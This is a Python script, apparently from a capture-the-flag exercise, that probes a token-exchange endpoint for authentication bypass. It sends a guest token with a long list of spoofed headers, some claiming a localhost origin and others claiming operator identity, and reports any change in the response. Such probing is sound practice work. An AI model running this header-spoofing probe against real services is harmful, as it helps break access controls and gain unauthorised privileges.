#!/usr/bin/env python3
"""Header-trust probe on /api/token/exchange (localhost spoofing, identity headers)."""
import sys, json, time, urllib.request, urllib.error, base64
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw

def req(obj, headers=None):
    h = {"content-type": "application/json", "user-agent": gw.UA}
    if headers: h.update(headers)
    r = urllib.request.Request(gw.BASE + "/api/token/exchange", data=json.dumps(obj).encode(),
                               method="POST", headers=h)
    try:
        with urllib.request.urlopen(r, timeout=20) as resp:
            return resp.status, dict(resp.headers), resp.read()
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers), e.read()

def main():
    st, hd, b = gw.http_post_json("/api/session", {})
    tok = json.loads(b)["guest_token"]
    print("tok ok", flush=True)
    time.sleep(1.0)

    headers_list = [
        ("X-Forwarded-For", "127.0.0.1"), ("X-Real-IP", "127.0.0.1"), ("Forwarded", "for=127.0.0.1"),
        ("X-Client-IP", "127.0.0.1"), ("X-Originating-IP", "127.0.0.1"), ("X-Remote-Addr", "127.0.0.1"),
        ("X-Remote-IP", "127.0.0.1"), ("True-Client-IP", "127.0.0.1"), ("CF-Connecting-IP", "127.0.0.1"),
        ("X-Forwarded-User", "operator"), ("X-Remote-User", "operator"), ("X-Authenticated-User", "operator"),
        ("X-Auth-User", "operator"), ("X-Operator", "1"), ("X-Operator-Token", "operator"),
        ("X-Service", "blackbox-operator"), ("X-Internal", "1"), ("X-Debug", "1"),
        ("X-Role", "operator"), ("X-Blackbox-Access", "operator"), ("X-Access", "operator"),
        ("X-Access-Level", "operator"), ("X-Level", "operator"), ("X-Scope", "operator"),
        ("X-Channel", "oa"), ("X-Type", "operator"), ("X-Typ", "operator"),
    ]
    n = 0; diffs = 0
    for hn, hv in headers_list:
        st, hd, b = req({"guest_token": tok}, {hn: hv})
        n += 1
        if not (st == 400 and b.strip() == b'{"error":"bad request"}'):
            print("DIFF", hn, hv, "=>", st, b[:300], flush=True); diffs += 1
        time.sleep(1.0)
    # empty body + localhost header
    for hn, hv in [("X-Forwarded-For", "127.0.0.1"), ("X-Real-IP", "127.0.0.1")]:
        st, hd, b = req({}, {hn: hv})
        n += 1
        if not (st == 400 and b.strip() == b'{"error":"bad request"}'):
            print("DIFF-empty", hn, "=>", st, b[:300], flush=True); diffs += 1
        time.sleep(1.0)
    print("done n", n, "diffs", diffs, flush=True)

if __name__ == '__main__':
    main()
